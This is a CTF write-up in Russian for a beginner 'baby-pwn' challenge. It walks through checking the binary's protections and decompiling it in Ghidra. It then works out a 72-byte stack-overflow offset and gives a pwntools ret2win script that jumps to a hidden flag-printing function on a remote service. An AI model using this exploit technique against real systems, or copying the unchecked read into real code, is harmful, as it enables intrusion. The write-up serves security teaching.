# baby-pwn

## Описание

`files/baby-pwn` — консоль доступа «relay 7». На старте она печатает приглашение, читает имя
пользователя и затем отвечает `access denied`. Нужно заставить её выдать флаг.

Флаг на сервере лежит в `/app/flag.txt` рядом с бинарником.

## Решение

### Первичный осмотр файла

```
$ file files/baby-pwn
files/baby-pwn: ELF 64-bit LSB executable, x86-64, version 1 (SYSV),
dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0,
with debug_info, not stripped
```

```
$ readelf -h files/baby-pwn
  Class:                             ELF64
  Data:                              2's complement, little endian
  Type:                              EXEC (Executable file)
  Machine:                           Advanced Micro Devices X86-64
  Entry point address:               0x4010c0
```

```
$ readelf -lW files/baby-pwn | grep -E 'INTERP|GNU_STACK'
  INTERP         0x0000000000000394 0x0000000000400394 ... /lib64/ld-linux-x86-64.so.2
  GNU_STACK      0x0000000000000000 0x0000000000000000 ... RW     0x10
```

```
$ readelf -sW files/baby-pwn | grep -E 'reveal_flag|ask_name|main' | sort -k2
    12: 00000000004011a6   127 FUNC    LOCAL  DEFAULT   13 reveal_flag
    13: 0000000000401225    65 FUNC    LOCAL  DEFAULT   13 ask_name
    40: 0000000000401266    66 FUNC    GLOBAL DEFAULT   13 main
```

Что это даёт:

- `Type: EXEC` и адреса вида `0x40xxxx` — бинарник **non-PIE**
- `GNU_STACK ... RW` без флага `E` — **NX включён**;
- в таблице символов нет `__stack_chk_fail` — **канарейки нет**;
- таблица символов не вырезана (**not stripped**), поэтому имена функций видны сразу.

`checksec` для полноты:

```
$ checksec --file=files/baby-pwn
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
```

### Анализ в Ghidra

После импорта и автоанализа в списке функций сразу бросается в глаза `reveal_flag` —
на неё нет ни одной ссылки из кода. Декомпиляция выглядит примерно так:

```c
void reveal_flag(void)
{
    char flag[128];
    FILE *fp = fopen("flag.txt", "r");

    if (fp == NULL) {
        puts("flag.txt is missing");
        return;
    }
    if (fgets(flag, sizeof(flag), fp) != NULL)
        fputs(flag, stdout);
    fclose(fp);
    _exit(0);
}
```

Это и есть «скрытая» функция: она открывает `flag.txt`, печатает содержимое и завершает процесс
через `_exit(0)`, поэтому возвращаться ей некуда и портить стек не нужно.

Рядом — уязвимая функция чтения имени:

```c
void ask_name(void)
{
    char name[64];

    puts("identify yourself:");
    read(STDIN_FILENO, name, 256);   /* 256 байт в буфер на 64 */
    printf("welcome, %.64s\n", name);
}
```

Ассемблер `ask_name` подтверждает раскладку стека:

```
0x401225: push   rbp
0x401226: mov    rbp, rsp
0x401229: sub    rsp, 0x40        ; буфер name[64]
0x401237: lea    rax, [rbp - 0x40]
0x40123b: mov    edx, 0x100       ; 256 байт
0x401243: mov    edi, 0
0x401248: call   read
...
0x401264: leave
0x401265: ret
```

`main` вызывает `ask_name`, печатает `access denied` и возвращает 0 — то есть после `leave; ret`
в `ask_name` управление уходит по сохранённому адресу возврата, который мы и перезапишем.

### Переполнение и смещение 72

Раскладка кадра `ask_name` (пролог `push rbp; mov rbp, rsp; sub rsp, 0x40`):

| адрес относительно `rbp` | содержимое |
|---|---|
| `rbp-0x40 .. rbp-0x01` | `char name[64]` |
| `rbp+0x00 .. rbp+0x07` | сохранённый `rbp` |
| `rbp+0x08 .. rbp+0x0f` | сохранённый адрес возврата (`RIP`) |

`read` пишет 256 байт, начиная с `rbp-0x40`, поэтому:

- 64 байта — сам буфер;
- ещё 8 байт — сохранённый `rbp`;
- начиная с **72-го байта** — сохранённый адрес возврата.

Итого смещение до `RIP` = **72**. Перезаписываем его адресом `reveal_flag` (`0x4011a6`), и `ret`
в конце `ask_name` уводит исполнение в функцию, печатающую флаг. Канарейки нет, NX не мешает —
мы не исполняем свой код, а переиспользуем существующий.

### Эксплуатация (pwntools)

Официальное решение `solution/solve.py` берёт адрес из символов ELF (никаких захардкоженных
констант) и собирает полезную нагрузку через `p64`. Ядро решения:

```python
from pwn import ELF, context, p64, remote

elf = ELF("files/baby-pwn", checksec=False)
context.binary = elf
payload = b"A" * 72 + p64(elf.symbols["reveal_flag"])

context.log_level = "error"
io = remote(input("Host: "), int(input("Port: ")))
io.sendline(payload)
print(io.recvall(timeout=5).decode(errors="replace"))
```

Байты полезной нагрузки:

```
00000040  41 41 41 41 41 41 41 41  a6 11 40 00 00 00 00 00
```

Смещения 0..63 — буфер `name`, 64..71 — сохранённый `rbp` (забит `'A'`), 72..79 — сохранённый
`RIP`, в который записан `0x4011a6` (`reveal_flag`).

`sendline` добавляет `\n`, который `read` тоже забирает в буфер, но он остаётся после
перезаписанного адреса возврата и ни на что не влияет.
